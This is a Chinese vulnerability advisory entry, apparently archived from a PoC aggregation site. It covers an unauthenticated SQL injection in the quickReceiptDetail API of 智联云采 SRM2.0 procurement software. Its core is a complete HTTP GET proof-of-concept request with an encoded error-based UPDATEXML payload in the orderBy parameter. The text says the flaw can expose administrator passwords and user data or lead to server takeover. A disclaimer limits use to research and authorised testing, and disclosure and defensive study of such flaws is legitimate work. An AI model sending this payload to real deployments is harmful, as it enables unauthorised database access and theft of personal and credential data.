---
title: 智联云采 SRM2.0 /adpweb/api/srm/delivery/quickReceiptDetail SQL 注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: ''
product: 智联云采SRM2.0
published: '2024-11-29'
poc: Public
language: http
source: https://gobysec.net/updates#Zhilian
biupoc_url: https://poc.biu.life/ti/hVp16_e0h34bUkeCNF9K9XtZvSMo1gbvrtMjp6fSGCYI4guh1b82VwSQsOursTwKQL2CPRGrgX-4FQJrl4LiSHkmB-6I6i0H2mBbnTlE3QsJI2uYxpZHpI6wlm19IMWBBW4GuM-vcdOXYnQ
references:
- https://github.com/adysec/POC/blob/main/wpoc/%E6%99%BA%E4%BA%92%E8%81%94%E7%A7%91%E6%8A%80%E6%9C%89%E9%99%90%E5%85%AC%E5%8F%B8/SRM%E6%99%BA%E8%81%94%E4%BA%91%E9%87%87%E7%B3%BB%E7%BB%9FquickReceiptDetail%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/3462916.html
- https://blog.csdn.net/mashiro_hibiki/article/details/144032790
- https://cn-sec.com/archives/3414630.html
- https://ddpoc.com/DVB-2024-8480.html
- https://github.com/Nriver/wy876-POC
- https://www.wlaqsys.com/archives/13133
- https://blog.csdn.net/2303_77176437/article/details/143978513
---

# 智联云采 SRM2.0 /adpweb/api/srm/delivery/quickReceiptDetail SQL 注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/hVp16_e0h34bUkeCNF9K9XtZvSMo1gbvrtMjp6fSGCYI4guh1b82VwSQsOursTwKQL2CPRGrgX-4FQJrl4LiSHkmB-6I6i0H2mBbnTlE3QsJI2uYxpZHpI6wlm19IMWBBW4GuM-vcdOXYnQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：智联云采SRM2.0
- **收录日期**：2024-11-29
- **PoC 状态**：Public

## 描述

智联云采 SRM2.0的/adpweb/api/srm/delivery/quickReceiptDetail 接口存在SQL注入漏洞。未经身份验证的远程攻击者可以利用此漏洞获取数据库中的敏感信息，如管理员后台密码和用户个人信息。在高权限情况下，攻击者甚至可以向服务器中写入木马，进一步获取服务器系统权限。

## PoC

```http
GET /adpweb/api/srm/delivery/quickReceiptDetail?orderBy=%28UPDATEXML%288058%2CCONCAT%280x2e%2C0x71707a7671%2C%28SELECT+%28ELT%288058%3D8058%2C1%29%29%29%2C0x71766a7671%29%2C3521%29%29 HTTP/1.1
Host: 
Accept-Encoding: gzip
Connection: keep-alive
User-Agent: Mozilla/5.0 (Windows NT 10.0; WOW64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/[REDACTED] Safari/537.36
```

独立文件：[`pocs/2024/2024_智联云采-srm2-0-adpweb-api-srm-delivery-quickreceiptdetail-sql-注入漏洞.http`](../../pocs/2024/2024_智联云采-srm2-0-adpweb-api-srm-delivery-quickreceiptdetail-sql-注入漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#Zhilian
- https://github.com/adysec/POC/blob/main/wpoc/%E6%99%BA%E4%BA%92%E8%81%94%E7%A7%91%E6%8A%80%E6%9C%89%E9%99%90%E5%85%AC%E5%8F%B8/SRM%E6%99%BA%E8%81%94%E4%BA%91%E9%87%87%E7%B3%BB%E7%BB%9FquickReceiptDetail%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/3462916.html
- https://blog.csdn.net/mashiro_hibiki/article/details/144032790
- https://cn-sec.com/archives/3414630.html
- https://ddpoc.com/DVB-2024-8480.html
- https://github.com/Nriver/wy876-POC
- https://www.wlaqsys.com/archives/13133
- https://blog.csdn.net/2303_77176437/article/details/143978513
